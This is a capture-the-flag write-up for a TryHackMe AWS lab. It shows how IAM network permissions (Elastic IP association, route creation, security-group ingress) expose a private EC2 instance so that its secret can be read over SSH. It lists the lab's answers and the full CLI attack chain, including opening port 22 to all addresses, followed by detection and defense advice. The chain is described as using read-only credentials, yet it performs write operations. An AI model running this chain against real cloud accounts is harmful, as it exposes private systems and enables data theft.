---
tags:
  - CTF
  - TryHackMe
  - writeup
  - aws
  - cloud-offensive
  - ec2
  - exfiltration
  - iam
  - vpc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# AWS VPC Data Exfiltration — TryHackMe

## Summary
You have read-only AWS credentials to a target account. A secret lives on an EC2 instance in a **private subnet** with no internet access. The goal is to manipulate VPC networking constructs — EIP, route tables, security groups, NACLs — to route traffic to that private instance and exfiltrate the secret.

This is a capstone exercise in the THM "Attacking and Defending AWS" series.

---

## Answers

| Question | Answer |
|---|---|
| What was the value of `PublicIpv4Pool` in the `allocate-address` response? | `amazon` |
| What was the Name of the IGW? | `VPC-Capstone-IGW` |
| What is the description of the security group you compromised? | `Super Secure Security Group` |
| How many subnets are associated with the "VPC-Capstone Private Subnet NACL"? | `2` |
| What is the name of the secret space weapon? | `Illudium Q-36 Explosive Space Modulator` |

---

## Attack Chain

### Phase 1 — Allocate a Public IP (EIP)

The target EC2 instance is in a private subnet with no public IP. First step is allocating an Elastic IP from the AWS pool.

```bash
aws ec2 allocate-address
# PublicIpv4Pool: amazon
# Returns: AllocationId (eipalloc-xxxx), PublicIp
```

### Phase 2 — Find the Target ENI

```bash
aws ec2 describe-instances > instances.json
grep eni instances.json
# Grab NetworkInterfaceId (eni-xxxx) for the target instance
```

### Phase 3 — Associate EIP to the ENI

```bash
aws ec2 associate-address \
  --network-interface-id eni-xxxx \
  --allocation-id eipalloc-xxxx
```

The instance now has a public IP — but traffic still can't reach it because the route table doesn't route internet traffic to this subnet.

> [!important] EIP Alone is Not Enough
> Associating an Elastic IP gives the instance a public address, but traffic still requires three things to flow: a route to the IGW in the subnet's route table, an allowing security group rule, and a permissive NACL. All three layers must be addressed in order.

### Phase 4 — Add an Internet Route to the Private Subnet

```bash
# Get IGW ID (Name: VPC-Capstone-IGW)
aws ec2 describe-internet-gateways

# Get the Route Table ID for the private subnet
aws ec2 describe-route-tables > route-tables.json

# Add a default route pointing to the IGW
aws ec2 create-route \
  --route-table-id rtb-xxxx \
  --destination-cidr-block 0.0.0.0/0 \
  --gateway-id igw-xxxx
```

### Phase 5 — Enumerate and Bypass Security Group

The instance is protected by **"Super Secure Security Group"** — enumerate its rules and identify what inbound traffic is permitted.

```bash
aws ec2 describe-security-groups
# Note the SG description and inbound rules
# Modify if necessary to allow SSH (port 22)
aws ec2 authorize-security-group-ingress \
  --group-id sg-xxxx \
  --protocol tcp \
  --port 22 \
  --cidr 0.0.0.0/0
```

### Phase 6 — Enumerate NACLs

NACLs (Network Access Control Lists) are stateless and applied at the subnet level — they can block traffic even if the SG allows it.

> [!tip] Enumerate NACLs Separately From Security Groups
> NACLs evaluate before security groups and can silently block traffic. If your SG rules look correct but traffic is not flowing, check NACLs next. They process rules in number order and stop at the first match.

```bash
aws ec2 describe-network-acls
# "VPC-Capstone Private Subnet NACL" — associated with 2 subnets
# Check for DENY rules blocking inbound SSH
```

Modify any blocking NACL rules as needed.

### Phase 7 — SSH In and Grab the Secret

```bash
ssh ec2-user@<public-ip> -i key.pem
# or use instance connect / SSM if key isn't available

cat /home/ec2-user/secret.txt
# Illudium Q-36 Explosive Space Modulator
```

---

## Attack Chain Summary

```
Allocate EIP
  → Associate EIP to target ENI (gives it a public IP)
  → Add 0.0.0.0/0 route to private subnet route table via IGW
  → Enumerate + modify Security Group (Super Secure Security Group)
  → Check NACL rules (VPC-Capstone Private Subnet NACL — 2 subnets)
  → SSH in → read secret
```

---

## Key Concepts

**Elastic IP (EIP)**
A static public IPv4 address you allocate from AWS and associate with an ENI. An attacker with `ec2:AllocateAddress` and `ec2:AssociateAddress` permissions can assign a public IP to any ENI — including one on a "private" instance.

**Route Tables**
Subnet-level routing rules. A private subnet has no `0.0.0.0/0` route. Adding one via an IGW makes the subnet publicly routable. Requires `ec2:CreateRoute` permission.

**Internet Gateway (IGW)**
The VPC's on-ramp to the internet. Exists at the VPC level — a private subnet just doesn't have a route table entry pointing to it. One permission call bridges that gap.

**Security Groups vs NACLs**
Security Groups are stateful, instance-level, allow-only. NACLs are stateless, subnet-level, and support explicit DENY rules. Both must be checked. NACLs are often overlooked — and their stateless nature means you need both inbound and outbound rules.

**The Core Attack Pattern**
AWS IAM permissions on network primitives (`ec2:AllocateAddress`, `ec2:AssociateAddress`, `ec2:CreateRoute`, `ec2:AuthorizeSecurityGroupIngress`) are often granted too broadly because they seem "non-destructive." Combined, they allow an attacker to route internet traffic directly to any instance in the account.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| SCPs denying `ec2:CreateRoute` to `0.0.0.0/0` | Prevents private subnet exposure |
| CloudTrail alerting on `AuthorizeSecurityGroupIngress` | Detects SG rule modification |
| GuardDuty | Detects unusual EC2 API activity patterns |
| VPC Flow Logs | Captures unexpected inbound traffic to private subnets |
| Least-privilege IAM | Limits blast radius of compromised credentials |

---

## Tools

| Tool | Purpose |
|---|---|
| `aws ec2 allocate-address` | Allocate Elastic IP |
| `aws ec2 describe-instances` | Find target ENI |
| `aws ec2 associate-address` | Attach EIP to ENI |
| `aws ec2 describe-internet-gateways` | Find IGW ID |
| `aws ec2 create-route` | Add internet route to private subnet |
| `aws ec2 describe-network-acls` | Enumerate NACL rules |
| `aws ec2 authorize-security-group-ingress` | Open SG inbound port |

---

## Lessons Learned

1. **"Private subnet" is a routing concept, not a security boundary.** An instance in a private subnet becomes publicly reachable the moment you add an EIP and a route to the IGW. Defense requires SCP-level controls, not just architecture assumptions.

> [!warning] "Private Subnet" is a Convention, Not a Control
> There is no AWS-enforced concept of a private subnet. It is simply a subnet without an IGW route. Anyone with `ec2:CreateRoute` can add one. Use SCPs to deny `ec2:CreateRoute` with `0.0.0.0/0` destination as a guardrail.

2. **Network permissions are underestimated in IAM reviews.** `ec2:CreateRoute` and `ec2:AssociateAddress` don't look dangerous in isolation. In context, they're a full exfiltration path.

3. **Check NACLs and SGs independently.** NACLs block traffic before it reaches the instance. A wide-open SG means nothing if the NACL has a DENY. Always enumerate both.

4. **VPC Endpoints as an alternative exfil path.** A VPC Endpoint can route traffic from a private subnet directly to an S3 bucket you control — no IGW, no public IP, no route table change needed. Harder to detect, covered in the Lambda Data Exfiltration room.

---

## Related Rooms

- AWS VPC — Attack and Defense (prerequisite theory)
- AWS Lambda — Data Exfiltration (VPC Endpoint exfil variant)

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `ssh` | Remote shell access |

---

*TryHackMe — AWS VPC Data Exfiltration | Pwned*
